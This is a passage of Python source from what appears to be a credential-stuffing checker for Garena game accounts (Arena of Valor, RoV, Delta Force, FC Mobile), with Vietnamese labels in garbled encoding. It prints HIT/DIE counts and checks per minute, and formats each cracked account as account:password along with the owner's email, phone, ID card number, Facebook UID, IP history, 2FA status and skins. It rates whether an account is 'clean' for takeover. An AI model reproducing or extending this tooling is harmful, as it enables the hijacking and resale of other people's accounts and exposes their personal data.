    _sess_cc  = (r.get('last_session_country') or '').strip()
    _sess_dt  = (r.get('last_session_time') or '').strip()
    if _sess_ip:
        _sess_str = f"{_sess_ip} [{_sess_cc}]"
        if _sess_dt: _sess_str += f"  {_sess_dt}"
        row("IP Garena", _sess_str, C.GRAY)

    aov_rank = r.get('aov_rank', '')
    aov_lv   = r.get('aov_level', 0)
    aov_reg  = r.get('aov_reg_time', '')
    aov_server = r.get('aov_server', '')
    if aov_server:
        row("Server", aov_server, C.CYAN)
    if aov_rank:
        row("Rank", _format_rank(aov_rank), C.MAGENTA)
    if aov_lv:
        row("Level",    str(aov_lv))
    if aov_reg:
        row("NgĂ y Ä‘Äƒng kĂ½", aov_reg)
    # Ban details
    ban_raw = r.get('aov_banned', 'NO')
    if _is_yes(ban_raw):
        kt_player = r.get('_kt_player') or {}
        ban_info  = kt_player.get('banInfo') or {}
        unban_ts  = ban_info.get('unbanTime', 0)
        if unban_ts:
            try:
                import datetime as _dt2
                unban_str = _dt2.datetime.fromtimestamp(int(unban_ts)).strftime('%d/%m/%Y %H:%M')
                row("BAN Ä‘áº¿n", unban_str, C.RED)
            except Exception:
                pass
        ban_reason = (ban_info.get('reason') or '').strip()
        if ban_reason:
            row("LĂ½ do BAN", ban_reason, C.RED)
    # Sale item history
    item_history = r.get('aov_item_history') or []
    if item_history:
        recent = item_history[:5]
        hist_parts = []
        for it in recent:
            ts = (it.get('createdAt') or '')[:10]
            extra = (it.get('extra') or it.get('source') or '?')[:20]
            cost = it.get('costStr') or ''
            hist_parts.append(f"{ts} {extra}({cost})" if cost else f"{ts} {extra}")
        row("Lá»‹ch sá»­ mua", ' | '.join(hist_parts), C.GRAY)

    total_sk   = sk.get('total_skins', 0)
    total_chmp = sk.get('total_champs', 0)
    cp         = sk.get('cp', 0)
    row("Skin/Champ", f"{total_sk} skins / {total_chmp} champs  QH={cp}",
        C.GREEN if total_sk else C.GRAY)

    for tier, label in (('sss','SSS'), ('ss','SS'), ('anime','Anime')):
        cnt = sk.get(tier, 0)
        if cnt:
            names = ', '.join(sk.get(f'{tier}_list', [])[:5])
            row(f"{label}({cnt})",  names, C.CYAN)

    # â”€â”€ RoV Thailand â”€â”€
    rov_name   = (r.get('rov_name') or '').strip()
    rov_server = (r.get('rov_server') or '').strip()
    rov_sk     = r.get('rov_skins') or {}
    if rov_name or rov_server or rov_sk:
        print(sep)
        if rov_name:
            row("RoV Name",   rov_name, C.MAGENTA)
        if rov_server:
            row("RoV Server", rov_server, C.CYAN)
        rov_role_id = r.get('rov_role_id', 0)
        if rov_role_id:
            row("RoV Role ID", str(rov_role_id))
        if rov_sk:
            rov_total = rov_sk.get('total_skins', 0)
            rov_cp    = rov_sk.get('cp', 0)
            row("RoV Skin/CP", f"{rov_total} skins  QH={rov_cp}",
                C.GREEN if rov_total else C.GRAY)
            for tier, lbl in (('sss','SSS'),('ss','SS'),('anime','Anime')):
                cnt = rov_sk.get(tier, 0)
                if cnt:
                    names = ', '.join(rov_sk.get(f'{tier}_list', [])[:4])
                    row(f"RoV {lbl}({cnt})", names, C.CYAN)

    # â”€â”€ Delta Force â”€â”€
    df_name  = (r.get('df_nickname') or '').strip()
    df_rank  = (r.get('df_rank') or '').strip()
    df_level = r.get('df_level', 0)
    df_m     = r.get('df_matches', 0)
    df_w     = r.get('df_wins', 0)
    df_kd    = r.get('df_kd', '')
    if df_name or df_rank or df_level:
        print(sep)
        row("DF Name",   df_name or '?', C.MAGENTA)
        if df_rank:
            row("DF Rank",   df_rank, C.CYAN)
        if df_level:
            row("DF Level",  str(df_level))
        if df_m:
            wr = f"{df_w*100//df_m}%" if df_m else "0%"
            kd_s = f"  K/D={df_kd}" if df_kd else ""
            row("DF Matches", f"{df_m} ({df_w}W / {wr}){kd_s}", C.GREEN)
    elif r.get('delta_force'):
        df_info = r.get('delta_force') or {}
        df_err = df_info.get('df_intl_error') or df_info.get('df_cms_error') or df_info.get('df_api_error') or ''
        if df_err:
            row("Delta Force", f"[{df_err}]", C.GRAY)

    # â”€â”€ Security signals â”€â”€
    suspicious = int(r.get('suspicious', 0) or 0)
    if suspicious:
        row("!! Suspicious", str(suspicious), C.RED)
    garena_created = r.get('garena_created', '')
    if garena_created:
        row("Táº¡o GR",   garena_created)
    ll = r.get('last_login', '')
    if ll:
        row("ÄÄƒng nháº­p", _fmt_last_login(ll), C.YELLOW)

    tinh_trang = _derive_tinh_trang(r)
    tt_color   = C.GREEN if tinh_trang == 'Acc Tráº¯ng' else (C.RED if 'Full' in tinh_trang or 'fetch fail' in tinh_trang else C.YELLOW)
    row("TĂ¬nh Tráº¡ng", tinh_trang, tt_color)

    print(sep + "\n")


def _print_result(r: dict, verbose: bool = False, stats: dict = None):
    status = r["status"]
    acc    = r['account']
    pw     = r['password']

    # Build live stats suffix
    stat_str = ""
    if stats is not None:
        done  = stats.get('done', 0)
        total = stats.get('total', 0)
        hits  = stats.get('hits', 0)
        inv   = stats.get('invalid', 0)
        err   = stats.get('error', 0)
        pct   = f"{done*100//total}%" if total else "0%"
        stat_str = _c(C.GRAY, f" [{done}/{total} {pct}  ") + \
                   _c(C.GREEN, f"HIT:{hits}") + _c(C.GRAY, " ") + \
                   _c(C.RED, f"DIE:{inv}") + _c(C.GRAY, " ") + \
                   _c(C.YELLOW, f"ERR:{err}") + _c(C.GRAY, "]")

    if status == "HIT":
        _print_hit_box(r)
        if verbose and r.get('session_key'):
            print(_c(C.GRAY, f"  SessKey: {r['session_key']}"))
    elif status == "INVALID":
        print(_c(C.RED, f"\n âœ˜ [DIE]") + _c(C.GRAY, f" {acc}:{pw}") + stat_str)
    elif status == "TIMEOUT":
        print(_c(C.YELLOW, f"\n â± [TIMEOUT]") + _c(C.GRAY, f" {acc}") + stat_str)
    elif status == "MISS":
        # Lá»c bá» MISS result=101/105/174 (tĂ i khoáº£n khĂ´ng pháº£i Garena) â€” khĂ´ng in
        detail = r.get('detail', '')
        skip_codes = ('result=101', 'result=105', 'result=174')
        if any(c in detail for c in skip_codes):
            return  # im láº·ng, khĂ´ng in
        print(_c(C.GRAY, f"\n ! [MISS]") + _c(C.GRAY, f" {acc} {detail}") + stat_str)
    else:
        detail = r.get('detail', '')
        print(_c(C.YELLOW, f"\n ! [{status}]") + _c(C.GRAY, f" {acc} {detail}") + stat_str)

def _print_bulk_status(stats: dict, started_at: float):
    """Single-line bulk progress to avoid log spam."""
    done  = stats.get('done', 0)
    total = stats.get('total', 0)
    hits  = stats.get('hits', 0)
    inv   = stats.get('invalid', 0)
    err   = stats.get('error', 0)
    white_hits = stats.get('white_hits', 0)
    white_shells = stats.get('white_shells', 0)
    pct   = f"{done*100//total}%" if total else "0%"
    elapsed = max(1.0, time.time() - started_at)
    cpm = int(done / elapsed * 60)
    line = (
        f"[{done}/{total}] {pct} | CPM:{cpm} | HIT:{hits} | DIE:{inv} | ERR:{err} | "
        f"WHITE:{white_hits} | SO_WHITE:{white_shells}"
    )
    sys.stdout.write(f"\r\033[K{line}")
    sys.stdout.flush()

# â”€â”€ Helpers â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
def _fmt_last_login(ts_str: str) -> str:
    """Format last login as relative date like 'HĂ´m Nay (HH:MM:SS dd/mm/yyyy)'."""
    if not ts_str:
        return 'N/A'
    import datetime as _dt
    try:
        dt = _dt.datetime.strptime(ts_str, '%Y-%m-%d %H:%M:%S')
        if dt.year < 2010:
            return 'ChÆ°a tá»«ng Ä‘Äƒng nháº­p'
            
        now = _dt.datetime.now()
        delta = (now.date() - dt.date()).days
        time_part = dt.strftime('%H:%M:%S %d/%m/%Y')
        if delta == 0:
            return f'HĂ´m Nay ({time_part})'
        elif delta == 1:
            return f'HĂ´m Qua ({time_part})'
        elif delta <= 7:
            return f'{delta} ngĂ y trÆ°á»›c ({time_part})'
        elif delta <= 30:
            return f'{delta // 7} tuáº§n trÆ°á»›c ({time_part})'
        elif delta <= 365:
            return f'{delta // 30} thĂ¡ng trÆ°á»›c ({time_part})'
        else:
            return f'{delta // 365} nÄƒm trÆ°á»›c ({time_part})'
    except Exception:
        return ts_str

def _skin_fmt(count: int, names: list) -> str:
    """Format skin tier: 'No Skin' or 'N [name1, name2]'."""
    if count == 0:
        return 'No Skin'
    return f"{count} [{', '.join(names)}]"

def _derive_tinh_trang(h: dict) -> str:
    """Derive account status description from bindings."""
    pw = h.get('password_set', False)
    
    # Email verified
    email_v = h.get('email_v', 0) or 0
    email_verified = h.get('email_verified', False)
    masked_email = h.get('masked_email', '')
    has_email = email_verified or email_v > 0
    # Náº¿u cĂ³ masked_email vĂ  khĂ´ng pháº£i toĂ n dáº¥u *
    if masked_email and masked_email.replace('*', '').replace('@', '').replace('.', ''):
        has_email = True
    
    # SÄT
    mobile_bound = h.get('mobile_bound', False)
    masked_phone = h.get('masked_phone', '')
    prefill_phone = (h.get('aov_prefill_mobile') or '').strip() or \
                    (h.get('fcmobile_prefill_mobile') or '').strip()
    has_phone = mobile_bound or bool(masked_phone) or bool(prefill_phone)
    
    fb = h.get('fb_linked', False)
    cccd = bool(h.get('idcard', '').replace('*', ''))
    auth = h.get('authenticator_enable', 0) or h.get('two_step_verify', 0)
    
    parts = []
    if has_phone:   parts.append('SÄT')
    if has_email:   parts.append('Mail')
    if fb:          parts.append('FB')
    if cccd:        parts.append('CCCD')
    if auth:        parts.append('2FA')
    if pw:          parts.append('Pass')
    
    # BAN status (aov_banned = 'YES'/'NO' from kientuong)
    is_banned = _is_yes(h.get('aov_banned', ''))

    suspicious = int(h.get('suspicious', 0) or 0)

    total = len(parts)
    if total == 0:
        base = 'Acc Tráº¯ng'
    elif total >= 4:
        base = 'Full Info'
    else:
        base = 'Acc DĂ­nh ' + ' + '.join(parts)

    suffix = []
    if is_banned:
        suffix.append('BAN')
    if suspicious:
        suffix.append('Suspicious')
    if suffix:
        return base + ' [' + ' + '.join(suffix) + ']'
    return base

def _normalize_country(code: str) -> str:
    if not code:
        return "UNKNOWN"
    code = str(code).strip().upper()
    mapping = {
        "AF": "AFGHANISTAN",
        "AX": "Ă…LAND ISLANDS",
        "AL": "ALBANIA",
        "DZ": "ALGERIA",
        "AS": "AMERICAN SAMOA",
        "AD": "ANDORRA",
        "AO": "ANGOLA",
        "AI": "ANGUILLA",
        "AQ": "ANTARCTICA",
        "AG": "ANTIGUA AND BARBUDA",
        "AR": "ARGENTINA",
        "AM": "ARMENIA",
        "AW": "ARUBA",
        "AU": "AUSTRALIA",
        "AT": "AUSTRIA",
        "AZ": "AZERBAIJAN",
        "BS": "BAHAMAS",
        "BH": "BAHRAIN",
        "BD": "BANGLADESH",
        "BB": "BARBADOS",
        "BY": "BELARUS",
        "BE": "BELGIUM",
        "BZ": "BELIZE",
        "BJ": "BENIN",
        "BM": "BERMUDA",
        "BT": "BHUTAN",
        "BO": "BOLIVIA, PLURINATIONAL STATE OF",
        "BQ": "BONAIRE, SINT EUSTATIUS AND SABA",
        "BA": "BOSNIA AND HERZEGOVINA",
        "BW": "BOTSWANA",
        "BV": "BOUVET ISLAND",
        "BR": "BRAZIL",
        "IO": "BRITISH INDIAN OCEAN TERRITORY",
        "BN": "BRUNEI DARUSSALAM",
        "BG": "BULGARIA",
        "BF": "BURKINA FASO",
        "BI": "BURUNDI",
        "KH": "CAMBODIA",
        "CM": "CAMEROON",
        "CA": "CANADA",
        "CV": "CAPE VERDE",
        "KY": "CAYMAN ISLANDS",
        "CF": "CENTRAL AFRICAN REPUBLIC",
        "TD": "CHAD",
        "CL": "CHILE",
        "CN": "CHINA",
        "CX": "CHRISTMAS ISLAND",
        "CC": "COCOS (KEELING) ISLANDS",
        "CO": "COLOMBIA",
        "KM": "COMOROS",
        "CG": "CONGO",
        "CD": "CONGO, THE DEMOCRATIC REPUBLIC OF THE",
        "CK": "COOK ISLANDS",
        "CR": "COSTA RICA",
        "HR": "CROATIA",
        "CU": "CUBA",
        "CW": "CURAĂ‡AO",
        "CY": "CYPRUS",
        "CZ": "CZECH REPUBLIC",
        "DK": "DENMARK",
        "DJ": "DJIBOUTI",
        "DM": "DOMINICA",
        "DO": "DOMINICAN REPUBLIC",
        "EC": "ECUADOR",
        "EG": "EGYPT",
        "SV": "EL SALVADOR",
        "GQ": "EQUATORIAL GUINEA",
        "ER": "ERITREA",
        "EE": "ESTONIA",
        "ET": "ETHIOPIA",
        "FK": "FALKLAND ISLANDS (MALVINAS)",
        "FO": "FAROE ISLANDS",
        "FJ": "FIJI",
        "FI": "FINLAND",
        "FR": "FRANCE",
        "GF": "FRENCH GUIANA",
        "PF": "FRENCH POLYNESIA",
        "TF": "FRENCH SOUTHERN TERRITORIES",
        "GA": "GABON",
        "GM": "GAMBIA",
        "GE": "GEORGIA",
        "DE": "GERMANY",
        "GH": "GHANA",
        "GI": "GIBRALTAR",
        "GR": "GREECE",
        "GL": "GREENLAND",
        "GD": "GRENADA",
        "GP": "GUADELOUPE",
        "GU": "GUAM",
        "GT": "GUATEMALA",
        "GG": "GUERNSEY",
        "GN": "GUINEA",
        "GW": "GUINEA-BISSAU",
        "GY": "GUYANA",
        "HT": "HAITI",
        "HM": "HEARD ISLAND AND MCDONALD ISLANDS",
        "VA": "HOLY SEE (VATICAN CITY STATE)",
        "HN": "HONDURAS",
        "HK": "HONG KONG",
        "HU": "HUNGARY",
        "IS": "ICELAND",
        "IN": "INDIA",
        "ID": "INDONESIA",
        "IR": "IRAN, ISLAMIC REPUBLIC OF",
        "IQ": "IRAQ",
        "IE": "IRELAND",
        "IM": "ISLE OF MAN",
        "IL": "ISRAEL",
        "IT": "ITALY",
        "JM": "JAMAICA",
        "JP": "JAPAN",
        "JE": "JERSEY",
        "JO": "JORDAN",
        "KZ": "KAZAKHSTAN",
        "KE": "KENYA",
        "KI": "KIRIBATI",
        "KR": "KOREA, REPUBLIC OF",
        "KW": "KUWAIT",
        "KG": "KYRGYZSTAN",
        "LV": "LATVIA",
        "LB": "LEBANON",
        "LS": "LESOTHO",
        "LR": "LIBERIA",
        "LY": "LIBYA",
        "LI": "LIECHTENSTEIN",
        "LT": "LITHUANIA",
        "LU": "LUXEMBOURG",
        "MO": "MACAO",
        "MK": "MACEDONIA, THE FORMER YUGOSLAV REPUBLIC OF",
        "MG": "MADAGASCAR",
        "MW": "MALAWI",
        "MY": "MALAYSIA",
        "MV": "MALDIVES",
        "ML": "MALI",
        "MT": "MALTA",
        "MH": "MARSHALL ISLANDS",
        "MQ": "MARTINIQUE",
        "MR": "MAURITANIA",
        "MU": "MAURITIUS",
        "YT": "MAYOTTE",
        "MX": "MEXICO",
        "FM": "MICRONESIA, FEDERATED STATES OF",
        "MD": "MOLDOVA, REPUBLIC OF",
        "MC": "MONACO",
        "MN": "MONGOLIA",
        "ME": "MONTENEGRO",
        "MS": "MONTSERRAT",
        "MA": "MOROCCO",
        "MZ": "MOZAMBIQUE",
        "MM": "MYANMAR",
        "NA": "NAMIBIA",
        "NR": "NAURU",
        "NP": "NEPAL",
        "NL": "NETHERLANDS",
        "NC": "NEW CALEDONIA",
        "NZ": "NEW ZEALAND",
        "NI": "NICARAGUA",
        "NE": "NIGER",
        "NG": "NIGERIA",
        "NU": "NIUE",
        "NF": "NORFOLK ISLAND",
        "MP": "NORTHERN MARIANA ISLANDS",
        "NO": "NORWAY",
        "OM": "OMAN",
        "PK": "PAKISTAN",
        "PW": "PALAU",
        "PS": "PALESTINE, STATE OF",
        "PA": "PANAMA",
        "PG": "PAPUA NEW GUINEA",
        "PY": "PARAGUAY",
        "PE": "PERU",
        "PH": "PHILIPPINES",
        "PN": "PITCAIRN",
        "PL": "POLAND",
        "PT": "PORTUGAL",
        "PR": "PUERTO RICO",
        "QA": "QATAR",
        "RE": "RĂ‰UNION",
        "RO": "ROMANIA",
        "RU": "RUSSIAN FEDERATION",
        "RW": "RWANDA",
        "BL": "SAINT BARTHĂ‰LEMY",
        "SH": "SAINT HELENA, ASCENSION AND TRISTAN DA CUNHA",
        "KN": "SAINT KITTS AND NEVIS",
        "LC": "SAINT LUCIA",
        "MF": "SAINT MARTIN (FRENCH PART)",
        "PM": "SAINT PIERRE AND MIQUELON",
        "VC": "SAINT VINCENT AND THE GRENADINES",
        "WS": "SAMOA",
        "SM": "SAN MARINO",
        "ST": "SAO TOME AND PRINCIPE",
        "SA": "SAUDI ARABIA",
        "SN": "SENEGAL",
        "RS": "SERBIA",
        "SC": "SEYCHELLES",
        "SL": "SIERRA LEONE",
        "SG": "SINGAPORE",
        "SX": "SINT MAARTEN (DUTCH PART)",
        "SK": "SLOVAKIA",
        "SI": "SLOVENIA",
        "SB": "SOLOMON ISLANDS",
        "SO": "SOMALIA",
        "ZA": "SOUTH AFRICA",
        "GS": "SOUTH GEORGIA AND THE SOUTH SANDWICH ISLANDS",
        "SS": "SOUTH SUDAN",
        "ES": "SPAIN",
        "LK": "SRI LANKA",
        "SD": "SUDAN",
        "SR": "SURINAME",
        "SJ": "SVALBARD AND JAN MAYEN",
        "SZ": "SWAZILAND",
        "SE": "SWEDEN",
        "CH": "SWITZERLAND",
        "SY": "SYRIAN ARAB REPUBLIC",
        "TW": "TAIWAN, PROVINCE OF CHINA",
        "TJ": "TAJIKISTAN",
        "TZ": "TANZANIA, UNITED REPUBLIC OF",
        "TH": "THAILAND",
        "TL": "TIMOR-LESTE",
        "TG": "TOGO",
        "TK": "TOKELAU",
        "TO": "TONGA",
        "TT": "TRINIDAD AND TOBAGO",
        "TN": "TUNISIA",
        "TR": "TURKEY",
        "TM": "TURKMENISTAN",
        "TC": "TURKS AND CAICOS ISLANDS",
        "TV": "TUVALU",
        "UG": "UGANDA",
        "UA": "UKRAINE",
        "AE": "UNITED ARAB EMIRATES",
        "GB": "UNITED KINGDOM",
        "US": "UNITED STATES",
        "UM": "UNITED STATES MINOR OUTLYING ISLANDS",
        "UY": "URUGUAY",
        "UZ": "UZBEKISTAN",
        "VU": "VANUATU",
        "VE": "VENEZUELA, BOLIVARIAN REPUBLIC OF",
        "VN": "VIET NAM",
        "VG": "VIRGIN ISLANDS, BRITISH",
        "VI": "VIRGIN ISLANDS, U.S.",
        "WF": "WALLIS AND FUTUNA",
        "EH": "WESTERN SAHARA",
        "YE": "YEMEN",
        "ZM": "ZAMBIA",
        "ZW": "ZIMBABWE",
        "84": "VIETNAM",
        "63": "PHILIPPINES",
        "66": "THAILAND",
        "62": "INDONESIA",
        "65": "SINGAPORE",
        "60": "MALAYSIA",
        "886": "TAIWAN",
        "91": "INDIA",
        "95": "MYANMAR",
        "855": "CAMBODIA",
        "856": "LAOS",
    }

    return mapping.get(code, code)

def _format_rank(rank: str) -> str:
    if not rank:
        return ""
    s = str(rank).strip()
    low = s.lower()
    low = re.sub(r"\s+", " ", low).strip()
    def _tail(src, pattern):
        t = re.sub(pattern, "", src).strip()
        t = re.sub(r"\s+", " ", t).strip()
        return t.upper()
    if "kim cÆ°Æ¡ng" in low or "kim cuong" in low or re.search(r"\bk\s*\.\s*c(?:uong|Æ°Æ¡ng)\b", low):
        return ("K.CÆ°Æ¡ng " + _tail(low, r"kim\s*c(?:uong|Æ°Æ¡ng)|k\s*\.\s*c(?:uong|Æ°Æ¡ng)")).strip()
    if "tinh anh" in low or "tinh_anh" in low or "tinh-anh" in low or "tinhanh" in low or re.search(r"\bt\s*\.\s*anh\b", low):
        return ("T.Anh " + _tail(low, r"tinh\s*anh|tinh_anh|tinh-anh|tinhanh|t\s*\.\s*anh")).strip()
    if "cao thá»§" in low or "cao thu" in low:
        return ("Cao Thá»§ " + _tail(low, r"cao\s*thá»§|cao\s*thu")).strip()
    if "thĂ¡ch Ä‘áº¥u" in low or "thach dau" in low:
        return ("ThĂ¡ch Äáº¥u " + _tail(low, r"thĂ¡ch\s*Ä‘áº¥u|thach\s*dau")).strip()
    if "chiáº¿n tÆ°á»›ng" in low or "chien tuong" in low:
        return ("Chiáº¿n TÆ°á»›ng " + _tail(low, r"chiáº¿n\s*tÆ°á»›ng|chien\s*tuong")).strip()
    if "báº¡ch kim" in low or "bach kim" in low:
        return ("B.Kim " + _tail(low, r"báº¡ch\s*kim|bach\s*kim")).strip()
    if "bac" in low or "báº¡c" in low:
        return ("Báº¡c " + _tail(low, r"báº¡c|bac")).strip()
    if "vĂ ng" in low or "vang" in low:
        return ("VĂ ng " + _tail(low, r"vĂ ng|vang")).strip()
    if "Ä‘á»“ng" in low or "dong" in low:
        return ("Äá»“ng " + _tail(low, r"Ä‘á»“ng|dong")).strip()
    return s

# â”€â”€ Bulk loader â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
def _format_hit_line(h: dict) -> str:
    """Format a HIT result in old aov.txt style with new fields appended."""
    sk = h.get('aov_skins', {})

    # â”€â”€ Email â”€â”€
    masked_email = h.get('masked_email', '')
    email_v = h.get('email_v', 0)
    has_masked_email = bool(masked_email and masked_email.replace('*', '').replace('@', '').replace('.', ''))
    if has_masked_email:
        ok = bool(h.get('email_verified')) or bool(int(email_v or 0))
        email_str = f"Yes [{masked_email}] ({'ÄĂƒ XĂC THá»°C' if ok else 'CHÆ¯A XĂC THá»°C'})"
    elif h.get('email_verified'):
        email_str = 'Yes [ÄĂƒ XĂC THá»°C]'
    else:
        email_str = 'No'

    # â”€â”€ SÄT â”€â”€
    # Uu tien so day du tu prefill, fallback sang masked_phone
    _prefill_phone = (h.get('aov_prefill_mobile') or '').strip() or \
                     (h.get('fcmobile_prefill_mobile') or '').strip()
    masked_phone = h.get('masked_phone', '')
    _best_phone = _prefill_phone or masked_phone
    if _best_phone:
        sdt_str = f'Yes [{_best_phone}]'
    elif h.get('mobile_bound'):
        sdt_str = 'Yes'
    else:
        sdt_str = 'No'

    # â”€â”€ Pass â”€â”€
    pass_str = 'Yes' if h.get('password_set') else 'No'

    # â”€â”€ FB â”€â”€
    _fb_uid_f = (h.get('fb_uid') or '').strip()
    fb_str = f'YES [{_fb_uid_f}]' if h.get('fb_linked') and _fb_uid_f else ('YES' if h.get('fb_linked') else 'NO')

    # â”€â”€ Ban â”€â”€
    ban_raw = h.get('aov_banned', 'NO')
    ban_str = 'YES' if _is_yes(ban_raw) else 'NO'

    # â”€â”€ CCCD (new) â”€â”€
    idcard = h.get('idcard', '')
    if idcard and idcard.replace('*', ''):
        cccd_str = f'Yes [{idcard}]'
    else:
        cccd_str = 'No'

    # â”€â”€ Authen (new) â”€â”€
    auth_en = h.get('authenticator_enable', 0)
    two_step = h.get('two_step_verify', 0)
    if auth_en:
        authen_str = 'Yes'
    elif two_step:
        authen_str = 'Yes (2FA)'
    else:
        authen_str = 'No'

    # Build parts in old format order
    parts = [f"{h['account']}:{h['password']}"]
    parts.append(f"UID={h.get('uid', '')}")
    nick = h.get('nickname', '')
    if nick:
        parts.append(nick)
    reg = (h.get('region', 'VIETNAM') or '').strip()
    if reg.upper() == "VN":
        reg = "VIETNAM"
    parts.append(f"Region={reg if reg else 'VIETNAM'}")
    ctry = (h.get("country") or "").strip()
    if ctry:
        parts.append(f"Country={ctry}")
    parts.append(f"SĂ²={h.get('shells', 0)}")
    parts.append(f"Email={email_str}")
    parts.append(f"SÄT={sdt_str}")
    parts.append(f"Pass={pass_str}")
    parts.append(f"FB={fb_str}")
    parts.append(f"BAN={ban_str}")

    ll = h.get('last_login', '')
    if ll:
        parts.append(f"Ä.nháº­p={ll}")

    gc = h.get('garena_created', '')
    if gc:
        parts.append(f"Táº¡o GR={gc}")

    fb_lt = h.get('fb_link_time', '')
    if fb_lt:
        parts.append(f"FB_Linked={fb_lt}")

    sess_ip = (h.get('last_session_ip') or '').strip()
    if sess_ip:
        sess_cc = (h.get('last_session_country') or '').strip()
        sess_dt = (h.get('last_session_time') or '').strip()
        parts.append(f"GarenaIP={sess_ip}[{sess_cc}] {sess_dt}".strip())

    aov_name = h.get('aov_name', '')
    if aov_name:
        parts.append(f"LQ={aov_name}")

    aov_server = h.get('aov_server', '')
    if aov_server:
        parts.append(f"Server={aov_server}")

    aov_rank = h.get('aov_rank', '')
    parts.append(f"Rank={_format_rank(aov_rank) if aov_rank else 'ChÆ°a cĂ³'}")

    aov_lv = h.get('aov_level', 0)
    if aov_lv:
        parts.append(f"Lv={aov_lv}")

    aov_reg = h.get('aov_reg_time', '')
    if aov_reg:
        parts.append(f"NgĂ y ÄK={aov_reg}")

    parts.append(f"Skin={sk.get('total_skins', 0)}")
    parts.append(f"TÆ°á»›ng={sk.get('total_champs', 0)}")
    parts.append(f"QH={sk.get('cp', 0)}")

    # â”€â”€ New fields â”€â”€
    parts.append(f"CCCD={cccd_str}")
    parts.append(f"Authen={authen_str}")
    aov_prefill = (h.get("aov_prefill_mobile") or "").strip()
    if aov_prefill and "*" not in aov_prefill:
        parts.append(f"LQ_SDT={aov_prefill}")

    # â”€â”€ RoV TH â”€â”€
    rov_name_h = (h.get('rov_name') or '').strip()
    if rov_name_h:
        parts.append(f"RoV={rov_name_h}")
    rov_server_h = (h.get('rov_server') or '').strip()
    if rov_server_h:
        parts.append(f"RoV_Server={rov_server_h}")
    rov_sk_h = h.get('rov_skins') or {}
    if rov_sk_h:
        parts.append(f"RoV_Skin={rov_sk_h.get('total_skins',0)}")
        parts.append(f"RoV_QH={rov_sk_h.get('cp',0)}")
        for tier, lbl in (('sss','SSS'),('ss','SS')):
            cnt = rov_sk_h.get(tier, 0)
            if cnt:
                parts.append(f"RoV_{lbl}({cnt})={', '.join(rov_sk_h.get(f'{tier}_list',[]))}")

    # â”€â”€ Skin tiers (only when > 0) â”€â”€
    ss_cnt = sk.get('ss', 0)
    if ss_cnt:
        parts.append(f"SS({ss_cnt})={', '.join(sk.get('ss_list', []))}")
    sss_cnt = sk.get('sss', 0)
    if sss_cnt:
        parts.append(f"SSS({sss_cnt})={', '.join(sk.get('sss_list', []))}")
    anime_cnt = sk.get('anime', 0)
    if anime_cnt:
        parts.append(f"Anime({anime_cnt})={', '.join(sk.get('anime_list', []))}")
    other_cnt = sk.get('other', 0)
    if other_cnt:
        parts.append(f"Other({other_cnt})={', '.join(sk.get('other_list', []))}")

    # â”€â”€ Delta Force â”€â”€
    df_nick = (h.get('df_nickname') or '').strip()
    if df_nick:
        parts.append(f"DF={df_nick}")
        df_rk = h.get('df_rank', '')
        if df_rk:
            parts.append(f"DF_Rank={df_rk}")
        df_lv = h.get('df_level', 0)
        if df_lv:
            parts.append(f"DF_Lv={df_lv}")
        df_mt = h.get('df_matches', 0)
        if df_mt:
            parts.append(f"DF_Match={df_mt}")

    # â”€â”€ Security signals â”€â”€
    if int(h.get('suspicious', 0) or 0):
        parts.append(f"Suspicious={h['suspicious']}")
    if h.get('init_ip'):
        parts.append(f"InitIP={h['init_ip']}")
    _lhist = h.get('login_history') or []
    if _lhist:
        _lh0 = _lhist[0]
        parts.append(f"LastIP={_lh0.get('ip','')} [{_lh0.get('country','')}] {_lh0.get('game','')} {_lh0.get('time','')}".strip())
    _sops = h.get('sensitive_ops') or []
    if _sops:
        _s0 = _sops[0]
        parts.append(f"SecOp={_s0.get('type','')} {_s0.get('time','')} {_s0.get('ip','')}".strip())

    # â”€â”€ TĂ¬nh Tráº¡ng â”€â”€
    parts.append(f"TĂ¬nh Tráº¡ng={_derive_tinh_trang(h)}")

    return ' | '.join(parts)

def _format_fc_line(h: dict) -> str:
    u = h.get("fcmobile_user") or {}
    if not isinstance(u, dict):
        u = {}
    acc = str(h.get("account", "") or "")
    pw = str(h.get("password", "") or "")
    lv = u.get("level", u.get("lv", h.get("aov_level", 0)))
    ovr = u.get("ovr", "")
    role = u.get("role", 0)
    point = u.get("Point", u.get("point", 0))
    bal = u.get("balance", u.get("Balance", 0))
    r_tcn = u.get("rankTCN", "")
    r_ddc = u.get("rankDDC", "")
    r_dgl = u.get("rankDGL", "")
    token = u.get("token", 0)

    fb_str = "YES" if h.get("fb_linked") else "NO"
    cmnd_str = "YES" if (h.get("idcard") or "").strip().replace("*", "") else "NO"
    mail_ok = bool(h.get("email_verified")) or bool(int(h.get("email_v", 0) or 0))
    masked_email = (h.get("masked_email") or "").strip()
    if masked_email:
        mail_str = f"{masked_email} ({'ÄĂƒ XĂC THá»°C' if mail_ok else 'CHÆ¯A XĂC THá»°C'})"
    else:
        mail_str = "YES" if mail_ok else "NO"
    sdt_str = "YES" if bool(h.get("mobile_bound")) else "NO"
    sdt_extra = " (Äá»•i Ä‘Æ°á»£c)" if sdt_str == "YES" and not (h.get("masked_phone") or "").strip() else ""
    auth_on = bool(int(h.get("authenticator_enable", 0) or 0)) or bool(int(h.get("two_step_verify", 0) or 0))
    auth_str = "Báº¬T" if auth_on else "Táº®T"

    last_topup = h.get("topup_time", 0) or 0
    prefill_mobile = (h.get("fcmobile_prefill_mobile") or "").strip()
    return (
        f"{acc}|{pw}||"
        f"LV: {lv}|OVR: {ovr}|ROLE: {role}|POINT: {point}|BALANCE: {bal}|"
        f"RANK_TCN: {r_tcn}|RANK_DDC: {r_ddc}|RANK_DGL: {r_dgl}|TOKEN: {token}|"
        f"Fb: {fb_str}|CMND: {cmnd_str}|Mail:{mail_str}|SÄT: {sdt_str}{sdt_extra}|"
